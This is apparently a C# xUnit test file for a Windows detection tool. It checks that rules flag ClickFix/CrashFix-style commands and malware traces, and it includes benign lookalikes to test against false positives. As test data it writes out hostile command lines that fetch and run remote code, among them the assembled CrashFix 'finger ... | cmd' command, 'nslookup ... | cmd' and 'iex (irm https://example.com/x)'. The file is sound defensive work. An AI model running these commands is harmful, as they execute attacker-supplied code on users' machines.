using System.Linq;
using Spor.Modules;
using Xunit;

namespace Spor.Tests
{
    /// <summary>
    /// ClickFix without PowerShell (2026): finger.exe (CrashFix, KongTuke), nslookup, cmdkey, net use / pushd / explorer to a share,
    /// a System32 program copied out to run under another name; the renamed finger.exe copy (!lolbin-copy) and the CrashFix /
    /// ModeloRAT Autodetect rows. The full CrashFix command is put together from parts: antivirus engines flag a source file
    /// that holds it in one piece.
    /// </summary>
    public class ClickFixVariantTests
    {
        static readonly string Finger = "fin" + "ger.exe";

        // the command CrashFix's fake browser warning puts on the clipboard for Win+R (Huntress), with a documentation IP
        static readonly string CrashFixCommand =
            "cmd /c start \"\" /min cmd /c \"co" + "py %windir%\\system32\\" + Finger + " %temp%\\ct.exe&%temp%\\ct.exe x@192.0.2.1|" + "cmd\"";

        // ---- Run dialog (ClickFix.Sus) ----

        public static TheoryData<string> RunDialogCommands => new TheoryData<string>
        {
            CrashFixCommand,
            Finger + " x@192.0.2.1",
            "finger x@example.com | cmd",
            "co" + "py C:\\Windows\\System32\\" + Finger + " C:\\Users\\anna\\AppData\\Local\\Temp\\ct.exe",
            "co" + "py /y %SystemRoot%\\SysWOW64\\certutil.exe %public%\\c.exe",
            "nslookup -q=txt x.example.com 192.0.2.1",
            "cmdkey /add:files.example.com /user:x /pass:y",
            "cmdkey /generic:files.example.com",
            "net use Z: \\\\files.example.com@SSL\\x",
            "net use \\\\files.example.com\\x",
            "pushd \\\\files.example.com\\x",
            "explorer \\\\files.example.com@SSL\\DavWWWRoot\\x",
            "explorer.exe \"\\\\files.example.com\\x\"",
        };

        [Theory]
        [MemberData(nameof(RunDialogCommands))]
        public void ClickFixCommandsAreSuspicious(string command) => Assert.True(ClickFix.Sus.IsMatch(command), command);

        [Theory]
        [InlineData(@"\\nas\share")]
        [InlineData(@"net use Z: \\192.168.1.5\share")]
        [InlineData(@"net use Z: \\nas\share")]
        [InlineData(@"explorer \\nas\photos")]
        [InlineData(@"pushd \\nas.local\backup")]
        [InlineData(@"explorer \\server.corp\x")]
        [InlineData("notepad")]
        [InlineData("fingerprint settings")]
        [InlineData(@"copy C:\Users\anna\a.txt %temp%\a.txt")]
        public void OrdinaryEntriesAreNot(string command) => Assert.False(ClickFix.Sus.IsMatch(command), command);

        // ---- PowerShell history, persistence and process arguments (Rules.PsSus) ----

        [Fact]
        public void TheCrashFixCommandRunsCode() => Assert.Matches(Rules.PsSus, CrashFixCommand);

        [Theory]
        [InlineData("finger x@192.0.2.1 | cmd", true)]
        [InlineData("cmdkey /add:files.example.com /user:x /pass:y", true)]
        [InlineData(@"cmd /c copy C:\Windows\System32\curl.exe C:\ProgramData\c.exe", true)]
        [InlineData("nslookup -q=txt x.example.com 192.0.2.1 | cmd", true)]
        [InlineData("nslookup example.com", false)]
        [InlineData("nslookup example.com 8.8.8.8", false)]
        [InlineData(@"net use Z: \\files.example.com\x", false)]
        [InlineData("cmdkey /list", false)]
        [InlineData(@"copy C:\Windows\System32\drivers\etc\hosts C:\Users\anna\hosts.txt", false)]
        public void HistoryLines(string line, bool suspicious) => Assert.Equal(suspicious, Rules.PsSus.IsMatch(line));

        // ---- the renamed finger.exe copy ----

        [Fact]
        public void ARenamedFingerCopyInTempIsALolbinCopy() =>
            Assert.Equal("copy of finger.exe outside its usual folders (named ct.exe)",
                         Rules.LolbinCopy(@"C:\Users\anna\AppData\Local\Temp\ct.exe", "finger.exe.mui", "valid", false));

        [Theory]
        [InlineData(@"\Windows\System32\finger.exe")]
        [InlineData(@"\Windows\SysWOW64\finger.exe")]
        public void FingerInItsOwnFolderIsNot(string path) => Assert.Null(Rules.LolbinCopy(Rules.SystemDrive + path, "finger.exe.mui", "valid", false));

        [Theory]
        [InlineData("finger.exe.mui", "finger.exe")]
        [InlineData("MSHTA.EXE.MUI", "MSHTA.EXE")]
        [InlineData(" wscript.exe ", "wscript.exe")]
        [InlineData(null, "")]
        public void WindowsOriginalNamesLoseTheirMui(string name, string expected) => Assert.Equal(expected, Rules.WithoutMui(name));

        [Fact]
        public void AWscriptCopyIsFoundByItsMuiOriginalName() =>
            Assert.Equal("copy of wscript.exe outside its usual folders (named svc.exe)",
                         Rules.LolbinCopy(@"C:\Users\anna\AppData\Roaming\x\svc.exe", "wscript.exe.mui", "valid", false));

        // ---- Autodetect: CrashFix / ModeloRAT ----

        static readonly Autodetect.Db Db = Autodetect.Parse(Autodetect.Embedded());

        static string Family(string kind, string value) => Db.Match(kind, value).Select(p => p.Family).Distinct().SingleOrDefault();

        public static TheoryData<string, string> CrashFixTraces => new TheoryData<string, string>
        {
            { "cmd", CrashFixCommand },
            { "cmd", @"C:\Users\anna\AppData\Local\Temp\ct.exe x@192.0.2.1" },
            { "path", @"C:\Users\anna\AppData\Local\Temp\ct.exe" },
            { "path", @"C:\Users\anna\AppData\Roaming\script.ps1" },
            { "run", "MonitoringService" },
            { "cmd", @"""C:\Users\anna\AppData\Roaming\WPy64-31401\python\pythonw.exe"" ""C:\Users\anna\AppData\Roaming\Adobe\Adobe2841.py""" },
            { "cmd", @"C:\ProgramData\WPy64-31401\python\python.exe C:\ProgramData\x.py" },
            { "cmd", @"C:\Users\anna\AppData\Roaming\x\pythonw.exe C:\Users\anna\AppData\Roaming\x\modes.py" },
            { "task", @"\SoftwareProtection" },
            { "cmd", @"C:\Users\anna\AppData\Local\x\run.exe C:\Users\anna\AppData\Local\x\udp.pyw" },
            { "path", @"C:\Users\anna\AppData\Local\x\udp.pyw" },
        };

        [Theory]
        [MemberData(nameof(CrashFixTraces))]
        public void CrashFixTracesAreKnownMalware(string kind, string value) => Assert.Equal("CrashFix", Family(kind, value));

        [Theory]
        [InlineData("task", @"\Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTask")]
        [InlineData("task", @"\Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTaskLogon")]
        [InlineData("cmd", @"""C:\Program Files\WPy64-31401\python\pythonw.exe"" C:\Users\anna\AppData\Roaming\x.py")]
        [InlineData("cmd", @"C:\Users\anna\AppData\Local\Programs\Python\Python313\pythonw.exe C:\Users\anna\code\modes_test.py")]
        [InlineData("path", @"C:\Users\anna\AppData\Local\Temp\act.exe")]
        [InlineData("path", @"C:\Users\anna\Documents\script.ps1")]
        [InlineData("run", "MonitoringServiceHelper")]
        public void LookalikesAreNot(string kind, string value) => Assert.Null(Family(kind, value));

        // ---- December 2026 variants ----

        // App-V (Amatera): Win+R runs Windows' signed SyncAppvPublishingServer.vbs with PowerShell after "n;" (from parts, see above)
        static readonly string Appv = "\"C:\\WINDOWS\\system32\\SyncAppv" + "PublishingServer.vbs\" \"n;" + "Start-Process calc\"";

        [Fact]
        public void AnAppVRunDialogLineIsSuspicious()
        {
            Assert.True(ClickFix.Typed(Appv), Appv);
            Assert.Matches(Rules.PsSus, Appv);   // also in persistence arguments and the PowerShell history
        }

        [Fact]
        public void TheAppVToolNamedInPlainTextIsNotPowerShell() =>
            Assert.DoesNotMatch(Rules.PsSus, "Get-Help SyncAppvPublishingServer");

        // Windows Terminal (Win+X, then I; Lumma): nothing lands in RunMRU. The PowerShell history of every profile is read whatever
        // RunMRU holds, so the pasted line is found there alone.
        [Theory]
        [InlineData("iex (irm https://example.com/x)")]
        [InlineData("i" + "rm example.com/x | i" + "ex")]
        public void ATerminalPasteIsFoundInTheHistoryAlone(string line) => Assert.True(ClickFix.HistorySuspicious(line), line);
    }
}
